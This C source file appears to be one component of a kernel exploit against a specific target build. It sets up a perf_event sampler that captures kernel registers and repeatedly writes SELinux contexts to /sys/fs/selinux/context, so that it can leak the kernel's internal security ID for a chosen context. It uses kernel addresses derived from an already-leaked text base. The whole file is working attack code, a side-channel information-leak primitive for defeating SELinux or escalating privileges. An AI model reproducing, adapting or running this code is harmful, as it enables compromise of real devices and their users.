#define _GNU_SOURCE
#include "sid_leak.h"

#include "target.h"

#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define SID_PERF_PAGES 256U
#define SID_MAX_ROWS 16U

struct sid_ring {
    int fd;
    struct perf_event_mmap_page *meta;
    const unsigned char *data;
    size_t data_size, map_size;
};

struct sid_vote {
    uint32_t sid;
    unsigned count;
};

struct sid_evidence {
    struct sid_vote votes[SID_MAX_ROWS];
    unsigned used, hits, samples, lost, malformed, throttled;
};

static void ring_copy(void *dst, const struct sid_ring *ring, uint64_t at,
                      size_t length) {
    size_t first = ring->data_size - (size_t)(at % ring->data_size);
    if (first > length) first = length;
    memcpy(dst, ring->data + at % ring->data_size, first);
    if (first < length)
        memcpy((unsigned char *)dst + first, ring->data, length - first);
}

static int in_sid_window(uint64_t pc) {
    return pc >= kaddr(OFF_SEL_WRITE_CONTEXT_SID_LO) &&
           pc < kaddr(OFF_SEL_WRITE_CONTEXT_SID_HI) && !(pc & 3U);
}

static int sid_pc_pair_ok(uint64_t ip, uint64_t pc) {
    uint64_t distance = ip > pc ? ip - pc : pc - ip;
    return in_sid_window(ip) && in_sid_window(pc) && distance <= 16U;
}

static void add_vote(struct sid_evidence *evidence, uint32_t sid) {
    evidence->hits++;
    for (unsigned i = 0; i < evidence->used; i++) {
        if (evidence->votes[i].sid == sid) {
            evidence->votes[i].count++;
            return;
        }
    }
    if (evidence->used < SID_MAX_ROWS)
        evidence->votes[evidence->used++] = (struct sid_vote){sid, 1};
    else
        evidence->malformed++;
}

static void drain_ring(struct sid_ring *ring, struct sid_evidence *evidence) {
    uint64_t head = __atomic_load_n(&ring->meta->data_head, __ATOMIC_ACQUIRE);
    uint64_t tail = ring->meta->data_tail;
    if (head < tail || head - tail > ring->data_size) {
        evidence->lost++;
        tail = head;
    }
    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header header;
        ring_copy(&header, ring, tail, sizeof(header));
        if (header.size < sizeof(header) || header.size > ring->data_size ||
            header.size > head - tail) {
            evidence->malformed++;
            tail = head;
            break;
        }
        if (header.type == PERF_RECORD_SAMPLE) {
            evidence->samples++;
            if ((header.misc & PERF_RECORD_MISC_CPUMODE_MASK) ==
                    PERF_RECORD_MISC_KERNEL &&
                header.size != sizeof(header) + 32U) {
                evidence->malformed++;
            } else if ((header.misc & PERF_RECORD_MISC_CPUMODE_MASK) ==
                           PERF_RECORD_MISC_KERNEL) {
                uint64_t values[4]; /* IP, ABI, x1, PC */
                ring_copy(values, ring, tail + sizeof(header),
                          sizeof(values));
                if (values[1] != PERF_SAMPLE_REGS_ABI_64) {
                    evidence->malformed++;
                } else if (sid_pc_pair_ok(values[0], values[3]) &&
                           values[2] > 0 && values[2] < 65536U) {
                    add_vote(evidence, (uint32_t)values[2]);
                }
            }
        } else if (header.type == PERF_RECORD_LOST ||
                   header.type == PERF_RECORD_LOST_SAMPLES) {
            evidence->lost++;
        } else if (header.type == PERF_RECORD_THROTTLE ||
                   header.type == PERF_RECORD_UNTHROTTLE) {
            evidence->throttled++;
        }
        tail += header.size;
    }
    if (tail != head) {
        evidence->malformed++;
        tail = head;
    }
    __atomic_store_n(&ring->meta->data_tail, tail, __ATOMIC_RELEASE);
}

static int start_ring(struct sid_ring *ring) {
    memset(ring, 0, sizeof(*ring));
    ring->fd = -1;
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = PERF_ATTR_SIZE_VER4;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    /* The exact .305 sel_write_context SID load window is only a few
     * instructions wide.  The original 20k period produced two otherwise
     * clean votes on the live target, just below the three-vote gate.  Match
     * the independently proven task-security sampler and collect longer;
     * uniqueness/loss/malformed gates and the minimum vote count stay strict. */
    attr.sample_period = 10007;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = (1ULL << 1) | (1ULL << 32);
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    attr.wakeup_events = 1;
    ring->fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1,
                            PERF_FLAG_FD_CLOEXEC);
    if (ring->fd < 0) return -1;
    long page = sysconf(_SC_PAGESIZE);
    if (page != 4096) return -1;
    ring->map_size = (size_t)page * (SID_PERF_PAGES + 1U);
    ring->meta = mmap(NULL, ring->map_size, PROT_READ | PROT_WRITE,
                      MAP_SHARED, ring->fd, 0);
    if (ring->meta == MAP_FAILED) return -1;
    ring->data = (const unsigned char *)ring->meta + page;
    ring->data_size = (size_t)page * SID_PERF_PAGES;
    if ((ring->meta->data_offset == 0) != (ring->meta->data_size == 0))
        return -1;
    if (ring->meta->data_offset) {
        if (ring->meta->data_offset >= ring->map_size ||
            ring->meta->data_size >
                ring->map_size - ring->meta->data_offset)
            return -1;
        ring->data = (const unsigned char *)ring->meta +
                     ring->meta->data_offset;
        ring->data_size = ring->meta->data_size;
    }
    if (ioctl(ring->fd, PERF_EVENT_IOC_RESET, 0) ||
        ioctl(ring->fd, PERF_EVENT_IOC_ENABLE, 0))
        return -1;
    return 0;
}

static void close_ring(struct sid_ring *ring) {
    if (ring->fd >= 0) (void)ioctl(ring->fd, PERF_EVENT_IOC_DISABLE, 0);
    if (ring->meta && ring->meta != MAP_FAILED)
        (void)munmap(ring->meta, ring->map_size);
    if (ring->fd >= 0) (void)close(ring->fd);
}

static int context_transaction(const char *context) {
    int fd = open("/sys/fs/selinux/context", O_RDWR | O_CLOEXEC);
    if (fd < 0) return -1;
    size_t length = strlen(context);
    ssize_t wrote = write(fd, context, length);
    char response[128] = {0};
    ssize_t got = wrote == (ssize_t)length
                      ? read(fd, response, sizeof(response) - 1U) : -1;
    int saved = errno;
    close(fd);
    errno = saved;
    if (wrote != (ssize_t)length || got <= 0) return -1;
    response[got] = 0;
    return strncmp(response, context, length) == 0 ? 0 : -1;
}

int resolve_policy_sid(const char *context, uint32_t *sid_out) {
    if (!context || !sid_out || !tas305_kernel_ptr(g_text_base) ||
        strlen(context) >= 96U)
        return -1;
    *sid_out = 0;
    struct sid_ring ring;
    if (start_ring(&ring)) {
        close_ring(&ring);
        return -1;
    }
    struct sid_evidence evidence = {0};
    struct timespec start = {0}, now = {0};
    if (clock_gettime(CLOCK_MONOTONIC, &start)) {
        close_ring(&ring);
        return -1;
    }
    unsigned calls = 0, failures = 0;
    for (; calls < 2000000U; calls++) {
        if (context_transaction(context)) failures++;
        if ((calls & 127U) == 127U) {
            drain_ring(&ring, &evidence);
            if (clock_gettime(CLOCK_MONOTONIC, &now)) {
                failures++;
                break;
            }
            int64_t elapsed = (int64_t)(now.tv_sec - start.tv_sec) *
                              1000000000LL +
                              (int64_t)now.tv_nsec - start.tv_nsec;
            if (elapsed < 0 || elapsed >= 3000000000LL) break;
        }
    }
    if (ioctl(ring.fd, PERF_EVENT_IOC_DISABLE, 0)) failures++;
    drain_ring(&ring, &evidence);
    close_ring(&ring);

    struct sid_vote best = {0};
    for (unsigned i = 0; i < evidence.used; i++)
        if (evidence.votes[i].count > best.count) best = evidence.votes[i];
    int ok = !failures && !evidence.lost && !evidence.malformed &&
             evidence.used == 1 && best.sid && best.count >= 3;
    printf("SID_RESOLVE context=%s calls=%u samples=%u hits=%u unique=%u "
           "sid=%u votes=%u lost=%u malformed=%u throttle=%u ok=%d\n",
           context, calls, evidence.samples, evidence.hits, evidence.used,
           best.sid, best.count, evidence.lost, evidence.malformed,
           evidence.throttled, ok);
    if (ok) *sid_out = best.sid;
    return ok ? 0 : -1;
}
